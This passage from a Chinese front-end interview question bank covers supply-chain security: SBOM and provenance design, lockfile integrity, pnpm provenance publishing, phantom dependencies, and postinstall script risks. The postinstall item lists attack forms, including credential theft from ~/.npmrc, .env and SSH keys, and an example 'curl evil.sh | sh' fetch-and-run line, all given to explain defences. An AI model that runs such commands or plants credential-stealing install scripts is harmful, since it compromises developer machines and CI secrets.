- 如果官方没有补丁，你会怎么处理？

**相关题目**：
- [FB-23-CO-B-008 npm audit](#FB-23-CO-B-008)
- [FB-23-SD-R-025 供应链安全防御体系](#FB-23-SD-R-025)

**参考资源**：
- [Google SRE - Incident Management](https://sre.google/sre-book/managing-incidents/)
- [NIST - Cybersecurity Incident Response](https://csrc.nist.gov/publications/detail/sp/800-61/final)

**口头回答版**：
> 应急响应流程分六步：告警触发、确认与影响评估、临时缓解、修复验证、全量修复发布、事后复盘。收到告警后先确认漏洞真实性和影响范围，看哪些项目、哪些代码路径受影响。Critical 级要先做临时缓解，比如 WAF 拦截、回滚版本、移除恶意包。修复方案可以是自动 audit fix，也可以是手动升级或替换依赖，修复后必须跑全量测试。最后要复盘，更新白名单和扫描规则。建议 critical 24 小时、high 7 天、moderate 30 天。

---

<a id="FB-23-SD-R-030"></a>
### FB-23-SD-R-030：如何设计前端构建产物的 SBOM 与可追溯体系？

**题型**：系统设计题
**难度**：⚫ 架构
**岗位层级**：架构师
**面试知识域**：23 包管理与供应链安全
**标签**：SBOM、可追溯、构建产物、供应链、签名
**出现频率**：中频
**预计回答时长**：15-30 分钟

**题目描述**：
请设计一套前端构建产物的 SBOM 与可追溯体系，使得任何时刻都能从线上运行的 JS/CSS 文件追溯到源码 commit、构建 CI、依赖版本和发布签名。

**参考答案**：

### 体系目标

- 每个线上产物都能对应到唯一的源码版本和构建记录。
- 每个产物都附带完整的 SBOM，列出所有依赖及来源。
- 支持快速定位漏洞影响范围、快速回滚。

### 整体架构

```text
源码仓库
   │
   ▼
CI/CD 构建
   ├── 生成产物（JS/CSS/HTML）
   ├── 生成 SBOM
   ├── 生成 Provenance Attestation
   ├── 对产物签名
   └── 上传到产物仓库
   │
   ▼
产物仓库 / CDN
   ├── 产物文件
   ├── .sbom.json
   ├── .provenance.json
   └── .signature
   │
   ▼
线上运行时
   └── 可验证签名、查询来源
```

### 关键环节

**1. SBOM 生成**

- 构建时使用 `npm sbom`、`@cyclonedx/cyclonedx-npm` 或 `pnpm sbom`。
- SBOM 包含：依赖名、版本、resolved URL、integrity、许可证、依赖关系。
- 与产物一起归档，文件名如 `app-1.2.3.sbom.json`。

**2. Provenance / Attestation**

- 在 GitHub Actions 中启用 npm provenance，记录：
  - 源码 commit SHA。
  - 工作流定义文件。
  - 构建参数和 runner 信息。
- 非 npm 产物可用 Sigstore cosign 生成 attestation。

**3. 签名**

- 使用组织私钥对产物哈希签名，或采用 Sigstore 无密钥签名。
- 签名文件随产物分发，部署时验证。

**4. 产物元数据**

```json
{
  "version": "1.2.3",
  "commit": "abc123",
  "branch": "main",
  "workflow": ".github/workflows/release.yml",
  "runId": "123456789",
  "sbom": "app-1.2.3.sbom.json",
  "provenance": "app-1.2.3.provenance.json",
  "signature": "app-1.2.3.sig"
}
```

**5. 查询与验证平台**

- 提供 Web 界面，输入产物版本或 hash 查询来源。
- 集成 CVE 数据库，一键扫描该版本 SBOM 的漏洞。
- 支持签名验证和 provenance 校验。

### 部署验证

- 部署脚本下载产物后，先验证签名和完整性。
- 如果验证失败，拒绝部署。
- 容器镜像中也保留 SBOM，方便运行时审计。

### 合规与审计

- 满足 SLSA Level 2/3 要求。
- 定期审计构建流水线和签名密钥安全。
- 密钥使用 KMS/HSM 管理，定期轮换。

**评分维度**：
- 能设计完整的可追溯架构（30%）
- 能说明 SBOM、Provenance、签名的生成方式（30%）
- 能给出产物元数据设计（20%）
- 能提到部署验证和合规要求（20%）

**常见错误**：
- 只生成 SBOM，不关联具体产物版本。
- 签名密钥管理不当，泄露后无法追溯。
- 产物部署时不做签名验证。
- 忽略运行时查询平台的建设。

**延伸追问**：
- 如果构建产物被 CDN 缓存，如何保证更新后的 SBOM 也能同步？
- 前端产物通常是公开的，签名验证怎么防止被绕过？

**相关题目**：
- [FB-23-SE-P-018 Sigstore 与 Provenance](#FB-23-SE-P-018)
- [FB-23-SE-P-021 SBOM 与许可证合规](#FB-23-SE-P-021)

**参考资源**：
- [SLSA Provenance](https://slsa.dev/provenance/v1)
- [CycloneDX - Attestations](https://cyclonedx.org/capabilities/attestations/)

**口头回答版**：
> 可追溯体系要让每个线上产物都能追溯到源码 commit、CI 构建、依赖版本和签名。构建时生成产物、SBOM、Provenance Attestation，并对产物签名，一起归档到产物仓库。SBOM 用 npm sbom 或 CycloneDX 生成，包含依赖和许可证。Provenance 用 GitHub Actions 的 npm provenance 或 Sigstore cosign，记录 commit 和工作流。部署时先验证签名和完整性。还要建一个查询平台，输入版本号就能查来源、扫漏洞。密钥要用 KMS 管理并定期轮换。

<a id="FB-23-CO-B-009"></a>
### FB-23-CO-B-009：content-addressable store 中版本号与内容哈希如何协同定位依赖？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：版本号、content-addressable-store
**出现频率**：低频
**预计回答时长**：3-5 分钟

**题目描述**：
在 npm/pnpm 的 content-addressable store 中，同一个包的不同版本会以 tarball 的内容哈希作为文件名或目录名进行存储。请解释：
1. 版本号（如 `lodash@4.17.21`）与内容哈希（integrity）各自解决什么问题？
2. 安装时包管理器如何通过版本号查找到对应哈希文件？
3. 当 registry 重新发布同一版本（publish 被覆盖）时，为什么 content-addressable store 能发现异常？

**参考答案**：

核心一句话：版本号解决"选哪个版本"的语义问题，内容哈希（integrity）解决"拿到的内容是不是被篡改过"的真实性问题，lockfile 是两者之间的可信映射表。

### 版本号与内容哈希的分工

- 版本号（SemVer）：`package.json` 中的 `^4.17.0` 这类范围表达兼容性意图，解析阶段由它决定安装哪个版本。
- 内容哈希（integrity）：发布时 registry 对 tarball 计算 SHA-512（SRI 格式 `sha512-...`），首次安装写入 lockfile；此后每次安装重新计算下载内容的哈希并与 lockfile 比对。文件内容变一个字节，哈希就完全不同。

### 协同定位流程（以 pnpm 为例）

1. 解析 `package.json` 的范围声明与 `pnpm-lock.yaml`，得到锁定版本（如 `lodash@4.17.21`）。
2. lockfile 的 `packages` 段记录了该版本的 `resolution.integrity`（tarball 哈希）与下载地址。
3. pnpm 的全局 store 是内容寻址的：包解压后的**每个文件以自身内容哈希作为文件名**存储（形如 `store/files/ab/abcd...`），两个版本之间未变化的文件天然共享，这是 pnpm 省磁盘的根源。
4. 安装时先按哈希查 store：命中则直接创建 hard link 到 `node_modules/.pnpm`，完全不下载；未命中则从 registry 下载 tarball，计算哈希与 lockfile 中的 integrity 比对，一致才写入 store 并链接。

npm 的本地缓存同理：`~/.npm/_cacache` 基于 cacache 实现，以 integrity 为 key 存储 tarball，属于典型的 content-addressable cache。

### 同版本被覆盖重发时的异常检测

- npm 官方 registry 禁止同版本覆盖发布（unpublish 也有 72 小时限制），但私有 registry、误操作或攻击者控制 registry 时仍可能发生。
- 覆盖后 tarball 内容变化 → 哈希变化 → 与 lockfile 中 integrity 不一致 → 安装直接抛 `EINTEGRITY` 错误中断，而不是静默装上不同的代码。
- 注意盲区：如果删掉 lockfile 整体重装，新的 integrity 会被无感知地接受。所以 lockfile 必须提交 Git，且 PR 中要 review lockfile diff 里的 `resolved`/`integrity` 变化。

### 最佳实践

- lockfile 提交 Git，CI 使用 `--frozen-lockfile`，把 lockfile 当作"版本号 → 内容哈希"的唯一可信映射。
- 私有 registry 开启不可变存储，禁止覆盖已发布版本。
- 切换镜像源时不要让工具静默重写 lockfile 中的 resolved/integrity，需人工确认。


**评分维度**：
- 能区分版本号与内容哈希的职责（35%）
- 能描述从版本号到哈希文件的查找流程（35%）
- 能说明同一版本被覆盖时的异常检测机制（20%）
- 能给出 lockfile 与 CI 最佳实践（10%）

**常见错误**：

- 认为"版本号唯一即内容唯一"：同一版本号在私有 registry 上可被覆盖重发，只有 integrity 比对能发现内容变化。
- 把 pnpm store 理解成"按 包名@版本 建目录存压缩包"：实际是文件级内容寻址，同包不同版本间未变化的文件只存一份。
- 遇到 `EINTEGRITY` 报错就删 lockfile 重装了事，不追查到底是本地缓存污染、镜像回源错误还是 registry 被篡改。
- 认为 integrity 只是缓存命中用的 key、属于性能优化，忽视它作为供应链安全校验的语义。


**延伸追问**：
- 如果 store 中已存在某个哈希文件，pnpm 如何确保项目内安装的是该版本的正确文件？
- npm 的 `package-lock.json` 与 pnpm 的 `pnpm-lock.yaml` 在 integrity 字段组织上有何差异？

**参考资源**：
- [npm Docs - package-lock.json](https://docs.npmjs.com/cli/v10/configuring-npm/package-lock-json)
- [pnpm - How peers are resolved](https://pnpm.io/how-peers-are-resolved)
- [W3C - Subresource Integrity](https://www.w3.org/TR/SRI/)

**口头回答版**：
> 版本号解决“我要哪个兼容版本”的问题，内容哈希解决“这个文件是不是原来的文件”的问题。包管理器解析 lockfile 拿到版本号和 integrity，先去全局 store 按哈希找文件，有就直接 hard link 复用；没有就下载并校验哈希。如果 registry 把同一个版本重新发布，文件哈希会变，安装就会报 EINTEGRITY 错误，这说明内容被篡改了。所以 lockfile 一定要提交，CI 要用 frozen-lockfile。

---

<a id="FB-23-SC-B-001"></a>
### FB-23-SC-B-001：如何为 pnpm 项目启用 npm provenance 并保证 lockfile 与构建来源可审计？

**题型**：场景设计题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：provenance、pnpm-lock.yaml
**出现频率**：高频
**预计回答时长**：3-5 分钟

**题目描述**：
npm 自 2023 年起支持 **provenance**，允许通过 Sigstore 公开证明“某个包确实由某个 CI 工作流构建并发布”。假设团队使用 pnpm 管理依赖，并希望在发布内部/公共包时满足供应链审计要求，请说明：
1. 发布侧如何配置 pnpm + GitHub Actions 生成 provenance attestation？
2. 消费侧如何通过 `npm audit signatures` 或 registry API 验证 provenance？
3. `pnpm-lock.yaml` 应如何与 provenance 信息联动，保证下游可追溯？

**参考答案**：

核心思路：发布侧在受支持的 CI 中用 `--provenance` 签发 Sigstore 证明，消费侧用 `npm audit signatures` 验证，lockfile 负责"装了什么"、provenance 负责"谁在哪个 CI 上构建的"，两者互补而不是替代。

### 发布侧配置（pnpm + GitHub Actions）

前置条件：

- pnpm ≥ 8.4（或 npm ≥ 9.5），支持 `publish --provenance`。
- 工作流必须声明 `id-token: write` 权限，用于向 Sigstore Fulcio 申请基于 OIDC 身份的短期证书。
- 公共包 + 公共仓库可直接使用；私有包要在 npm 公共 registry 上生成可公开验证的 provenance 需 npm 付费计划支持，否则应自建 Sigstore 实例（私有 Fulcio/Rekor）。

```yaml
name: Publish
on:
  push:
    tags: ['v*']
permissions:
  contents: read
  id-token: write
jobs:
  publish:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: pnpm/action-setup@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 20
          registry-url: https://registry.npmjs.org
      - run: pnpm install --frozen-lockfile
      - run: pnpm publish --access public --provenance --no-git-checks
        env:
          NODE_AUTH_TOKEN: $&#123;&#123; secrets.NPM_TOKEN &#125;&#125;
```

也可以在 `package.json` 中固定开启：`"publishConfig": { "provenance": true }`。发布后 npm 包页面会出现 "Published with provenance" 徽章，链接到 Rekor 透明日志中的构建证明（commit SHA、工作流文件、runner 环境）。

### 消费侧验证

- `npm audit signatures`：批量校验已安装依赖的 registry 签名与 provenance attestation。
- registry API：`GET https://registry.npmjs.org/{pkg}` 返回的 `dist.attestations` 字段包含 provenance 的 Sigstore bundle URL。
- 企业内部可部署私有 Sigstore 实例或在校验服务中固化可信身份（组织、仓库、工作流路径），防止"同名工作流伪造"。

### lockfile 与 provenance 的联动

- `pnpm-lock.yaml` 是静态证据：锁定版本、resolved URL、integrity，保证"每次装的内容一致"。
- provenance 是动态证据：证明"这个版本是从哪个 commit、哪个 CI 工作流构建发布的"。
- lockfile 本身不记录 provenance，落地时要靠 CI 把两者串起来：安装阶段 `--frozen-lockfile` + integrity 校验保证内容一致；审计阶段用 `npm audit signatures` 验证关键依赖来源；生成 SBOM 时把 provenance URL 一并记录，供法务/安全团队事后追溯。

### 注意事项

- provenance 证明的是"来源可信的构建过程"，不证明代码本身无恶意——源码被投毒后走正规 CI 发布，provenance 依然是绿的。
- 本地执行 `publish --provenance` 无法生成证明：OIDC 身份只能由受支持的 CI 环境（GitHub/GitLab Actions）签发。


**评分维度**：
- 能说明 pnpm + GitHub Actions 发布 provenance 的必要条件与配置（35%）
- 能描述消费侧验证方式（30%）
- 能解释 lockfile 与 provenance 的互补关系（25%）
- 能给出企业级审计建议（10%）

**常见错误**：

- 工作流忘记声明 `id-token: write`，发布时 provenance 生成失败还以为是 token 权限问题。
- 在本地机器上跑 `pnpm publish --provenance`，不理解 provenance 必须由 CI 的 OIDC 身份签发。
- 认为有了 provenance 就可以不做 lockfile/integrity 校验：前者证明来源，后者保证内容，缺一个环节都不完整。
- 把"带 provenance 徽章"当成"代码安全"：它只覆盖发布渠道，不覆盖源码本身被污染的情况。


**延伸追问**：
- 如果某个依赖没有 provenance，团队应如何评估是否允许使用？
- 私有 registry 如何复用 Sigstore 生态实现内部 provenance？

**参考资源**：
- [npm Docs - Generating provenance statements](https://docs.npmjs.com/generating-provenance-statements)
- [pnpm - Publishing with provenance](https://pnpm.io/package_json#publishconfigprovenance)
- [Sigstore - Rekor](https://docs.sigstore.dev/logging/overview/)

**口头回答版**：
> 发布侧用 pnpm publish --provenance，在 GitHub Actions 里要开 id-token: write 权限。发布后 npm 页面会有 provenance 徽章，指向 Sigstore 证明。消费侧可以用 npm audit signatures 或 registry API 验证。lockfile 记录装了什么版本和哈希，provenance 证明是谁在 CI 里构建的，两者要一起用。企业里可以在 SBOM 里把 provenance URL 记下来，方便审计。

---

<a id="FB-23-PE-B-001"></a>
### FB-23-PE-B-001：pnpm install 因版本冲突导致解析变慢，如何排查与优化？

**题型**：性能优化题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：版本冲突、CVE
**出现频率**：中频
**预计回答时长**：3-5 分钟

**题目描述**：
某大型 Monorepo 使用 pnpm，最近 `pnpm install` 时间从 2 分钟增长到 15 分钟。通过 `pnpm why` 发现多个核心依赖（如 `lodash`、`react`）存在多个 major 版本。请说明：
1. 哪些工具和命令可以快速定位版本冲突热点？
2. 为什么 peerDependencies 冲突会显著拖慢解析速度？
3. 在不破坏业务代码的前提下，有哪些优化手段（如 overrides、resolutions、peerDependencyRules）？

**参考答案**：

排查主线：先用数据定位慢在哪个阶段（解析、下载、链接、脚本），再针对版本分裂做收敛；多数"解析变慢"的根因是 peer 组合膨胀与版本碎片，而不是网络。

### 定位工具与命令

- `pnpm install --reporter=ndjson`：输出结构化日志，统计各阶段耗时，区分解析慢还是下载慢。
- `pnpm why <pkg>`：查看某个包被谁引入、分别是什么版本范围。
- `pnpm list --depth=Infinity` 或直接分析 `pnpm-lock.yaml`：统计同一包名出现几个版本，找出"版本爆炸"节点。
- 检查 `.npmrc`：是否直连 npmjs（网络慢），还是走了企业代理（排除网络因素后再查解析）。

### peerDependencies 冲突为何拖慢解析

pnpm 对 peer 的处理是严格的：同一个包在不同的 peer 依赖组合下会被安装为不同的"虚拟包"，目录形如 `.pnpm/foo@1.0.0(react@18.2.0)(react-dom@18.2.0)`。

- 若项目里 React 存在 17/18 两个 major，依赖 React 的每个库都要按组合各生成一份虚拟目录，组合数随 peer 数量近似指数增长。
- 每份虚拟目录都要写入 lockfile、建立链接，lockfile 体积和解析时间随之膨胀——这就是 peer dependency hell 对安装性能的直接影响。

### 优化手段（不破坏业务代码）

1. 收敛版本：

```json
{
  "pnpm": {
    "overrides": {
      "lodash": "^4.17.21",
      "react": "$react"
    }
  }
}
```

把所有传递依赖的 lodash 强制指向单一版本；`$react` 表示跟随直接依赖的版本。

2. Monorepo 内用 pnpm catalogs 统一公共依赖版本，从源头避免子包各写各的范围。
3. 对确知兼容的 peer 警告，用 `pnpm.peerDependencyRules.allowedVersions` 精确放宽个别组合，而不是全局关掉检查。
4. 开启 `dedupe-peer-dependents`（pnpm 9 起默认开启），把可复用的 peer 组合去重，显著减少虚拟目录数量。
5. 定期 `pnpm dedupe` 收敛 lockfile；CI 缓存 pnpm store（key 用 lockfile 哈希），避免重复下载。

### 验证与防回潮

- 优化后跑全量构建与测试：overrides 强压版本可能让某些库运行在未声明兼容的版本上。
- 在 PR 检查中监控 `pnpm-lock.yaml` 行数与单包版本数，激增时强制人工 review。


**评分维度**：
- 能列出定位版本冲突的工具命令（25%）
- 能解释 peerDependencies 冲突导致解析变慢的原理（30%）
- 能给出 overrides/peerDependencyRules 等优化方案（30%）
- 能提出 lockfile 治理与监控机制（15%）

**常见错误**：

- 不看 lockfile 数据就把锅甩给网络，盲目调 `network-concurrency`，而真正的大头是 peer 组合膨胀。
- 用 `strict-peer-dependencies=false` 或 `--force` 压制警告，版本分裂继续恶化，虚拟包越积越多。
- 把 yarn 的 `resolutions` 写法原样搬进 pnpm（或反过来），配置放错层级导致根本不生效。
- overrides 强压版本后不跑回归测试，某个库在不兼容的 React 版本上运行到生产才暴露。


**延伸追问**：
- `pnpm.peerDependencyRules.allowedVersions` 与 `overrides` 分别在什么场景下使用？
- 如果某个依赖必须保留两个 major 版本，如何在 lockfile 层面最小化影响？

**参考资源**：
- [pnpm - pnpm.overrides](https://pnpm.io/package_json#pnpmoverrides)
- [pnpm - peerDependencyRules](https://pnpm.io/package_json#pnpmpeerdependencyrules)
- [pnpm - Dedupe](https://pnpm.io/cli/dedupe)

**口头回答版**：
> 先用 pnpm why 和 pnpm list 看版本冲突热点。peer 冲突会拖慢解析，因为 pnpm 要为不同 peer 组合生成虚拟包。优化可以用 pnpm.overrides 强制统一版本，或者用 peerDependencyRules 放宽某些 peer 限制。还要定期 dedupe，监控 lockfile 行数。核心依赖最好只保留一个 major 版本。

---

<a id="FB-23-EN-B-001"></a>
### FB-23-EN-B-001：在 pnpm 项目中如何检测并清理幽灵依赖？

**题型**：工程化题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：hard link、幽灵依赖
**出现频率**：低频
**预计回答时长**：3-5 分钟

**题目描述**：
pnpm 通过严格依赖树和 hard link 大幅减少了幽灵依赖（phantom dependencies），但在从 npm/yarn Classic 迁移而来的项目中，代码里仍可能残留对未声明包的直接引用。请说明：
1. 为什么会出现“pnpm 项目仍有幽灵依赖”的现象？
2. 有哪些工具或脚本可以扫描出项目中的幽灵依赖？
3. 发现幽灵依赖后，修复流程是什么？如何防止回潮？

**参考答案**：

先说结论：pnpm 的严格依赖树能杜绝"新的"幽灵依赖，但挡不住迁移残留和人为放开 hoisting；检测靠静态扫描 + 运行时验证，防回潮靠 CI 门禁。

### 为什么 pnpm 项目仍可能有幽灵依赖

- 迁移残留：从 npm/yarn Classic 迁来的代码里，历史上能"蹭到"的间接依赖引用仍然写得通——尤其迁移期为了跑通临时开了提升。
- 人为放开：`shamefully-hoist=true` 会把所有依赖提升到根 `node_modules`；`public-hoist-pattern[]=*eslint*` 会把匹配的包提升到虚拟 store 的公共目录（`.pnpm/node_modules`），项目代码同样可以解析到。
- Monorepo 跨包引用：子包 A 依赖子包 B，代码里直接 import 了 B 的某个依赖，而 A 的 package.json 没声明——根 workspace 层面的依赖可能恰好能解析到它。
- 工具链掩盖：部分构建工具/Jest 预设自带模块解析兜底，本地能跑，CI 干净环境就炸。

### 扫描工具与方法

- ESLint 规则 `import/no-extraneous-dependencies`（eslint-plugin-import）：要求所有被 import 的包必须在最近的 package.json 中声明，Monorepo 下配合 resolver 识别 workspace 链接。
- `depcheck` / `knip`：批量扫描未使用依赖与缺失声明的依赖，适合作为定期体检。
- 运行时验证：在子包目录执行 `pnpm exec node -e "require('some-pkg')"`，未声明的包在严格结构下会直接抛 `Cannot find module`。
- 迁移期专项动作：先关闭 `shamefully-hoist` 跑一遍全量安装 + 构建 + 测试，让所有隐式引用一次性暴露。

### 修复流程与防回潮

1. 补声明：把缺失的包加到**真正 import 它的那个子包**的 `dependencies`/`devDependencies`，版本范围参考实际依赖树中解析到的版本。
2. 清冗余：扫描出的"声明了但没引用"的包一并移除。
3. 收口子：移除 `.npmrc` 中遗留的 `shamefully-hoist` 和过宽的 `public-hoist-pattern`，只保留明确需要提升的包（如某些 eslint 插件生态）。
4. 上门禁：`import/no-extraneous-dependencies` 设为 error 级；CI 执行 `pnpm install --frozen-lockfile` + 构建 + depcheck，任一失败即阻断合并。


**评分维度**：
- 能解释 pnpm 项目仍出现幽灵依赖的原因（25%）
- 能列举 2-3 种扫描工具及其配置要点（30%）
- 能给出修复流程与防回潮措施（30%）
- 能结合 Monorepo 场景说明（15%）

**常见错误**：

- 认为"换了 pnpm 幽灵依赖就自动清零"：迁移期残留引用加上 hoisting 配置，旧问题原样保留。
- depcheck 扫出缺失依赖后图省事加到 Monorepo 根 package.json：应该加到真正引用它的子包，否则子包独立发布/构建时仍然缺依赖。
- 把 `no-extraneous-dependencies` 配成 warn 级别，新代码持续引入幽灵依赖而无人感知。
- 为兼容某个老工具长期开着 `shamefully-hoist`，等于放弃 pnpm 的依赖隔离，还误以为问题已解决。


**延伸追问**：
- 如果某个包必须被 hoist 到顶层（如原生模块），应如何配置 `public-hoist-pattern`？
- depcheck 的 false positive 通常有哪些？如何消减？

**参考资源**：
- [pnpm - Phantom dependencies](https://pnpm.io/next/blog/2020-05-27/flat-node-modules-is-not-the-only-way)
- [eslint-plugin-import no-extraneous-dependencies](https://github.com/import-js/eslint-plugin-import/blob/main/docs/rules/no-extraneous-dependencies.md)
- [depcheck](https://github.com/depcheck/depcheck)

**口头回答版**：
> pnpm 项目也可能有幽灵依赖，比如从 npm 迁移过来的残留，或者开了 shamefully-hoist。可以用 eslint-plugin-import 的 no-extraneous-dependencies 规则、depcheck、knip 来扫描。修复就是把缺失依赖加到真正引用的子包里，移除没引用的依赖，关掉不必要的 hoist。CI 里要设门禁，防止回潮。

---

<a id="FB-23-SE-B-001"></a>
### FB-23-SE-B-001：npm install 生命周期脚本（postinstall）有哪些供应链风险？企业应如何防御？

**题型**：安全题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：安装流程、依赖树
**出现频率**：高频
**预计回答时长**：3-5 分钟

**题目描述**：
`postinstall`、`preinstall`、`install` 等生命周期脚本会在 `npm install` 时自动执行，这是供应链攻击的高频入口。请说明：
1. 攻击者可能通过生命周期脚本实施哪些具体攻击？
2. 企业级防御应从哪些层面入手（CI、Registry、运行时、治理）？
3. 如何在保证开发效率的前提下，安全地使用确实需要 postinstall 的依赖（如原生模块）？

**参考答案**：

核心认知：`preinstall`/`install`/`postinstall` 会在依赖安装时以当前用户权限执行任意代码——你安装的每一个传递依赖都在你的机器上跑代码，这是供应链攻击性价比最高的入口。

### 典型攻击形式

- 凭据窃取：读取 `~/.npmrc`、`.env`、SSH 私钥、云厂商凭证（AWS/GCP），通过 HTTPS/DNS 外发。`~/.npmrc` 里的 publish token 被偷后可进一步发布恶意版本，形成蠕虫式扩散。
- 远程执行与持久化：`curl evil.sh | sh` 拉取二阶段载荷，写 crontab/启动项。
- 构建投毒：修改 `node_modules` 中其他包的代码、篡改 lockfile、向构建产物注入后门（如针对 webpack 构建过程的恶意 loader）。
- CI 定向攻击：CI runner 上往往挂着 `NPM_TOKEN`、`GITHUB_TOKEN` 等高权限 secrets，postinstall 脚本读取环境变量即可打包外发。
- 真实案例：event-stream（2018）、coa/rc/ua-parser-js（2021）被劫持后在安装脚本中窃取凭据或挖矿。

### 企业级分层防御

1. Registry 层：所有安装走企业私有代理 registry，新包先扫描后放行；对带安装脚本的包单独标记、重点审查。
2. CI 层：
   - 默认 `ignore-scripts=true`（`.npmrc` 或 CLI 参数），安装与构建分阶段。
   - CI runner 最小权限、secrets 按需挂载、限制出网（egress 白名单）。
   - 确需脚本的包走白名单显式执行：pnpm 用 `onlyBuiltDependencies`（package.json 中列出允许构建的包，默认全部不执行安装脚本），yarn Berry 用 `trustedDependencies`，npm 生态可引入 `@lavamoat/allow-scripts` 做白名单管理。
3. 开发机层：同样默认 `--ignore-scripts`，需要构建原生模块时 `pnpm rebuild sharp` 按需触发。
4. 治理层：新增依赖审批时检查其 `scripts` 字段；依赖升级 PR 若新增/变更安装脚本必须人工 review；audit/SCA 工具接入 CI 门禁。

### 安全使用原生模块

- 优先选提供预编译二进制的包（esbuild、sharp 等），避免本地 node-gyp 编译。
- 用白名单机制精确放行，而不是为装一个包把 `ignore-scripts` 全局关掉。


**评分维度**：
- 能列举 postinstall 相关的具体攻击形式（30%）
- 能从 Registry/CI/运行时/治理四个层面给出防御措施（40%）
- 能说明如何安全使用原生模块（20%）
- 能提出治理与审计机制（10%）

**常见错误**：

- 认为"只用知名大包就安全"：event-stream、ua-parser-js 都是千万级周下载量的包，维护者账号被盗后通过安装脚本投毒。
- CI 直接 `npm install` 且 runner 挂载着 `NPM_TOKEN`，等于把所有传递依赖的安装脚本和发布凭据关在同一个房间里。
- 为装 esbuild 把 `ignore-scripts` 整体关掉，而不是用 `onlyBuiltDependencies` 白名单精确放行。
- 只审查直接依赖的 scripts 字段：恶意脚本通常刻意藏在三四层传递依赖里逃避 review。


**延伸追问**：
- 如果某个依赖的 postinstall 脚本必须运行，如何在 CI 中审查其内容？
- pnpm 的 `onlyBuiltDependencies` 与 npm 的 `--ignore-scripts` 有何差异？

**参考资源**：
- [npm Docs - scripts](https://docs.npmjs.com/cli/v10/using-npm/scripts)
- [pnpm - onlyBuiltDependencies](https://pnpm.io/package_json#pnpmonlybuiltdependencies)
- [Snyk - npm install security](https://snyk.io/blog/ten-npm-security-best-practices/)

**口头回答版**：
> postinstall 脚本会在安装时执行任意代码，风险很高。攻击者可以用它执行远程命令、窃取环境变量、修改源码。企业要在 registry 层做扫描和签名验证，CI 里默认 ignore-scripts，需要时再在沙箱里跑。开发机也建议默认 ignore-scripts。原生模块比如 esbuild 可以加入 onlyBuiltDependencies 白名单。还要监控新增依赖的 postinstall 脚本。

---

<a id="FB-23-CP-B-001"></a>
### FB-23-CP-B-001：结合 package.json 规范与 lockfile 管理，谈谈依赖标准化的实践经验

**题型**：综合开放题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：标准化、依赖管理
**出现频率**：低频
**预计回答时长**：3-5 分钟

**题目描述**：
在一个多团队、多仓库的前端组织中，依赖管理经常出现版本碎片化、lockfile 冲突、scripts 命名混乱等问题。请结合 `package.json` 规范与 lockfile 管理，谈谈你会如何推进依赖标准化。

**参考答案**：

标准化要回答三个问题：声明怎么写（package.json 规范）、版本怎么锁（lockfile 管理）、组织怎么落（工具与流程）。只发文档不配门禁的规范化一定会烂尾。

### package.json 规范

1. 环境约束统一：`engines` 声明 Node 版本并开 `engine-strict`；`packageManager` 字段（如 `pnpm@9.15.0`）配合 Corepack 强制全团队同一包管理器同一版本。
2. 依赖分类清晰：运行时依赖进 `dependencies`，构建测试工具进 `devDependencies`，库的宿主依赖进 `peerDependencies` 并用 `peerDependenciesMeta` 标记可选；CI 里用 `depcheck`/`knip` 防止错位。
3. scripts 命名统一：`dev/build/test/lint/typecheck` 全组织一致，CI 模板才能复用；版本与发布相关脚本只允许通过统一工具（changesets 等）触发，禁止手动 `npm version`。
4. 库项目额外约定：`files`、`sideEffects`、`exports` 写法统一，避免发布产物参差。

### lockfile 管理

- 必须提交 Git；应用项目在 `.gitattributes` 中把 lockfile 标为 `merge=union` 或 linguist-generated，减少 review 噪音。
- CI 一律严格模式：`npm ci` / `yarn install --frozen-lockfile` / `pnpm install --frozen-lockfile`，禁止 CI 改写 lockfile。
- 升级流程：依赖变更必须独立 PR（不与业务代码混合），由 Renovate/Dependabot 自动发起，人工 review + 全量测试后合并；lockfile 冲突一律用包管理器重新生成，禁止手工编辑。

### 组织级落地

- 共享配置包：`@company/eslint-config`、`@company/tsconfig` 等以版本化包的形式分发，升级可追溯。
- Monorepo 内用 pnpm catalogs 集中管理公共依赖版本，消除子包范围漂移。
- 准入与度量：新增依赖登记（用途、许可证、维护状态）；每月看依赖总数、重复版本数、lockfile 冲突次数、过时依赖占比，碎片化严重的列专项收敛。
- 用 `@manypkg/cli` 在 CI 中检查 Monorepo 版本不一致与依赖分类错误，把规范变成会失败的检查项。


**评分维度**：
- 能从 package.json 字段、依赖分类、scripts 命名等角度提出规范（35%）
- 能说明 lockfile 提交、CI 严格模式、升级流程（30%）
- 能提出组织级治理手段（共享配置、审批、度量）（25%）
- 能结合自身项目经验举例（10%）

**常见错误**：

- 规范停在 Wiki 文档层：没有 lint 规则和 CI 门禁，三个迭代后没人遵守。
- 同一组织混用 npm/yarn/pnpm，lockfile 格式互不兼容，CI 缓存与审计脚本要维护三套。
- 依赖升级和业务改动混在一个 PR 里提交，线上出问题无法判断是代码还是依赖引起的。
- 手工编辑 lockfile 解冲突：integrity 被破坏、版本被改错都没有任何机器校验兜底。


**延伸追问**：
- 如何说服业务团队配合统一依赖升级，而不是各自为政？
- pnpm 的 `catalog:` 如何帮助 Monorepo 实现依赖版本标准化？

**参考资源**：
- [npm Docs - package.json](https://docs.npmjs.com/cli/v10/configuring-npm/package-json)
- [pnpm - Catalogs](https://pnpm.io/catalogs)
- [manypkg](https://github.com/Thinkmill/manypkg)

**口头回答版**：
> 依赖标准化要从 package.json 和 lockfile 两边抓。package.json 要统一 engines、packageManager、scripts 命名，依赖分类要清晰，peerDependencies 不能乱用。lockfile 必须提交，CI 用 frozen-lockfile。组织层面要有共享的 eslint/tsconfig 配置、新增依赖审批流程，用 Renovate 自动提升级 PR。还要定期统计依赖碎片化指标，推动统一升级。

---

<a id="FB-23-CA-B-001"></a>
### FB-23-CA-B-001：分析以下 workspace 引用代码的输出与原因

**题型**：代码分析题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
